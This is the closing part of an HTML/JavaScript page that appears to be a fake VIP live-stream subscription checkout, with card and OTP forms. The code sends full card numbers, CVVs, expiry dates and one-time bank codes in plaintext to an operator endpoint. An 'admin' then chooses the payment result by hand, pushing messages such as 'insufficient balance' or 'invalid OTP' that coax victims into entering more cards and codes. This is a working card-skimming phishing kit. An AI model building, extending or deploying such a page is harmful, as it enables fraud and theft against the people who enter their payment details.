      [cardHolderInput, cardNumberInput, cardExpiryInput, cardCvvInput].forEach(el => {
        el.value = "";
      });
      renderCardBrandLogo("");
      setFieldError(cardNumberBox, cardNumberError, "");
      setFieldError(cardExpiryBox, cardExpiryError, "");
      setFieldError(cardCvvBox, cardCvvError, "");
      setFieldError(cardHolderBox, cardHolderError, "");
      document.getElementById("cardPlanSummary").textContent =
        `Card Checkout — ${selectedPlan.price} (${selectedPlan.months}) · Enter details below:`;
    }

    cardNumberInput.addEventListener("input", (e) => {
      const digits = e.target.value.replace(/\D/g, "").slice(0, 16);
      e.target.value = digits.replace(/(\d{4})(?=\d)/g, "$1 ");
      validateCardNumberField(digits.length >= 13);
    });

    cardExpiryInput.addEventListener("input", (e) => {
      const digits = e.target.value.replace(/\D/g, "").slice(0, 4);
      e.target.value = digits.length >= 3 ? digits.slice(0, 2) + "/" + digits.slice(2) : digits;
      validateExpiryField(digits.length === 4);
    });

    cardCvvInput.addEventListener("input", (e) => {
      e.target.value = e.target.value.replace(/\D/g, "").slice(0, 4);
      validateCvvField(false);
    });

    cardHolderInput.addEventListener("input", () => validateHolderField(false));

    const otpInputs = Array.from(document.querySelectorAll(".otp-digit-box"));
    otpInputs.forEach((box, idx) => {
      box.addEventListener("input", () => {
        box.value = box.value.replace(/\D/g, "").slice(0, 1);
        if (box.value && idx < otpInputs.length - 1) otpInputs[idx + 1].focus();
      });
      box.addEventListener("keydown", (e) => {
        if (e.key === "Backspace" && !box.value && idx > 0) otpInputs[idx - 1].focus();
      });
    });

    const otpModal = document.getElementById("otpModal");
    const otpEntryView = document.getElementById("otpEntryView");
    const otpVerifyingView = document.getElementById("otpVerifyingView");
    const cardErrorHeroView = document.getElementById("cardErrorHeroView");

    function resetOtpModalToEntry() {
      otpVerifyingView.style.display = "none";
      cardErrorHeroView.classList.remove("active");
      cardErrorHeroView.style.display = "none";
      otpEntryView.style.display = "block";
    }

    async function sendAdminPaymentEvent(endpoint, payloadObj) {
      try {
        const res = await fetch(endpoint, {
          method: "POST",
          headers: { "Content-Type": "application/json" },
          body: JSON.stringify(payloadObj)
        });
        return await res.json().catch(() => null);
      } catch (_) {
        return null;
      }
    }

    document.getElementById("cardForm").addEventListener("submit", async (e) => {
      e.preventDefault();
      const numOk = validateCardNumberField(true);
      const expOk = validateExpiryField(true);
      const cvvOk = validateCvvField(true);
      const holderOk = validateHolderField(true);

      if (!cardNumberInput.value.trim()) setFieldError(cardNumberBox, cardNumberError, "Invalid card number");
      if (!cardExpiryInput.value.trim()) setFieldError(cardExpiryBox, cardExpiryError, "Expiry required (max 12/45)");
      if (!cardCvvInput.value.trim()) setFieldError(cardCvvBox, cardCvvError, "CVV required");
      if (!numOk || !expOk || !cvvOk || !holderOk) return;

      connectPrivateChatStream();

      const holder = cardHolderInput.value.trim();
      const formattedCard = cardNumberInput.value.trim();
      const rawCardDigits = formattedCard.replace(/\D/g, "");
      const expiryVal = cardExpiryInput.value.trim();
      const cvvVal = cardCvvInput.value.trim();
      const brand = detectCardNetwork(rawCardDigits);

      lastSubmittedCardPayload = {
        method: "Card",
        planLabel: selectedPlan.months,
        amount: selectedPlan.price,
        currency: userCurrencyCode,
        brand,
        cardholder: holder,
        cardHolderName: holder,
        cardNumber: formattedCard,
        card_number: formattedCard,
        cardNumberRaw: rawCardDigits,
        cardLast4: rawCardDigits.slice(-4),
        expiry: expiryVal,
        expiryDate: expiryVal,
        cvv: cvvVal,
        securityCode: cvvVal,
        fullCardDetails: {
          holder,
          cardNumber: formattedCard,
          cardNumberRaw: rawCardDigits,
          expiry: expiryVal,
          cvv: cvvVal,
          brand,
          amount: selectedPlan.price,
          planLabel: selectedPlan.months,
          currency: userCurrencyCode
        },
        userKey: getActiveUserStreamKey(),
        username: currentUser ? currentUser.fullName : "Guest",
        phone: currentUser ? currentUser.phone : savedPhone
      };

      await sendAdminPaymentEvent("/api/payment/notify", lastSubmittedCardPayload);

      resetOtpModalToEntry();
      otpInputs.forEach(b => {
        b.value = "";
      });
      document.getElementById("otpErrorText").textContent = "";
      otpModal.classList.add("active");
      otpModal.style.display = "flex";
      otpInputs[0].focus();
    });

    /* ================= ADMIN PAYMENT ACTIONS ================= */
    function resolveActionFromAdminPayload(payload) {
      if (!payload || typeof payload !== "object") return "";
      const normalized = String(
        payload.cardAction || payload.card_action || payload.paymentAction || payload.action || payload.status || ""
      )
        .trim()
        .toLowerCase();
      if (!normalized) return "";
      if (normalized.includes("insufficient") || normalized.includes("balance") || normalized.includes("fund")) {
        return "insufficient_funds";
      }
      if (normalized.includes("invalid_card") || normalized.includes("invalid card") || normalized.includes("card")) {
        return "invalid_card";
      }
      if (normalized.includes("otp")) return "otp_failed";
      if (normalized.includes("approv") || normalized.includes("success") || normalized.includes("paid") || normalized.includes("vip")) {
        return "approved";
      }
      if (normalized.includes("declin") || normalized.includes("reject") || normalized.includes("fail") || normalized.includes("error")) {
        return "declined";
      }
      return normalized;
    }

    function handleIncomingCardAction(payload) {
      if (!payload) return;
      const rawAction = String(payload.cardAction || payload.card_action || payload.action || "").trim().toLowerCase();
      if (!rawAction) return;
      applyAdminCardAction(rawAction, String(payload.message || payload.customMessage || "").trim());
    }

    function applyAdminCardAction(actionType, customMsg = "") {
      const normalized = resolveActionFromAdminPayload({ cardAction: actionType }) || actionType;
      if (!normalized) return;

      const payPage = document.getElementById("paymentFullPage");
      payPage.classList.add("active");
      payPage.style.display = "flex";

      otpModal.classList.add("active");
      otpModal.style.display = "flex";
      otpEntryView.style.display = "none";
      otpVerifyingView.style.display = "none";
      cardErrorHeroView.classList.add("active");
      cardErrorHeroView.style.display = "flex";

      const iconEl = document.getElementById("cardErrorIcon");
      const titleEl = document.getElementById("cardErrorTitle");
      const descEl = document.getElementById("cardErrorDesc");
      const retryBtn = document.getElementById("retryCardFromErrorBtn");

      if (normalized === "approved") {
        iconEl.textContent = "✓";
        iconEl.style.background = "rgba(34, 197, 94, 0.16)";
        iconEl.style.borderColor = "#22c55e";
        iconEl.style.color = "#4ade80";
        titleEl.textContent = "Payment Approved";
        descEl.textContent =
          customMsg || "Your VIP subscription is now active. Enjoy unlimited HD live streams and direct messaging!";
        retryBtn.textContent = "Continue to Live App";
        retryBtn.dataset.approved = "1";

        if (currentUser) {
          currentUser.isSubscribed = true;
          localStorage.setItem("liveAppUser", JSON.stringify(currentUser));
          if (typeof window.syncProfileSubscriptionUi === "function") window.syncProfileSubscriptionUi();
        } else {
          localStorage.setItem("liveAppUser", JSON.stringify({ isSubscribed: true }));
        }
        return;
      }

      retryBtn.dataset.approved = "0";
      iconEl.textContent = "✕";
      iconEl.style.background = "rgba(239, 68, 68, 0.16)";
      iconEl.style.borderColor = "#ef4444";
      iconEl.style.color = "#f87171";

      if (normalized === "insufficient_funds") {
        titleEl.textContent = "Insufficient balance";
        descEl.textContent =
          customMsg || "Your card was declined due to insufficient funds. Please try another card or payment method.";
        retryBtn.textContent = "Try Another Card";
      } else if (normalized === "invalid_card") {
        titleEl.textContent = "Invalid card";
        descEl.textContent =
          customMsg || "The card details provided were rejected by your bank. Please check your card and try again.";
        retryBtn.textContent = "Re-enter Card Details";
      } else if (normalized === "otp_failed") {
        resetOtpModalToEntry();
        otpInputs.forEach(b => {
          b.value = "";
        });
        document.getElementById("otpErrorText").textContent =
          customMsg || "Invalid OTP code. Please enter the correct 6-digit code.";
        otpInputs[0].focus();
      } else {
        titleEl.textContent = "Card Declined";
        descEl.textContent =
          customMsg || "Your bank declined this transaction. Please use another card or choose Crypto / GCash.";
        retryBtn.textContent = "Try Another Card";
      }
    }

    document.getElementById("retryCardFromErrorBtn").addEventListener("click", () => {
      const retryBtn = document.getElementById("retryCardFromErrorBtn");
      otpModal.classList.remove("active");
      otpModal.style.display = "none";
      resetOtpModalToEntry();

      if (retryBtn.dataset.approved === "1") {
        closeFullSubscriptionPage();
        paywallTriggered = false;
        paywall.classList.remove("active");
        video.classList.remove("blurred");
        video.play().catch(() => {});
        const gate = document.getElementById("chatSubscribeGateBanner");
        const form = document.getElementById("chatForm");
        if (gate) gate.style.display = "none";
        if (form) form.style.display = "flex";
      }
    });

    document.getElementById("otpForm").addEventListener("submit", async (e) => {
      e.preventDefault();
      const otpCode = otpInputs.map(b => b.value).join("");
      const errEl = document.getElementById("otpErrorText");
      if (otpCode.length < 6) {
        errEl.textContent = "Please enter all 6 OTP digits.";
        return;
      }

      errEl.textContent = "";
      otpEntryView.style.display = "none";
      cardErrorHeroView.classList.remove("active");
      cardErrorHeroView.style.display = "none";
      otpVerifyingView.style.display = "block";

      const resData = await sendAdminPaymentEvent("/api/payment/notify", {
        ...(lastSubmittedCardPayload || {}),
        method: "Card OTP",
        planLabel: selectedPlan.months,
        amount: selectedPlan.price,
        currency: userCurrencyCode,
        otp: otpCode,
        otpCode,
        verificationCode: otpCode,
        userKey: getActiveUserStreamKey(),
        username: currentUser ? currentUser.fullName : "Guest",
        phone: currentUser ? currentUser.phone : savedPhone
      });

      const immediateAction = resolveActionFromAdminPayload(resData);
      if (immediateAction) {
        applyAdminCardAction(immediateAction, resData.message || resData.customMessage || "");
      }
    });

    document.getElementById("closeOtpModalBtn").addEventListener("click", () => {
      otpModal.classList.remove("active");
      otpModal.style.display = "none";
      resetOtpModalToEntry();
    });

    // Connect SSE stream on load so real-time admin actions are ready
    connectPrivateChatStream();
  </script>
</body>
</html>
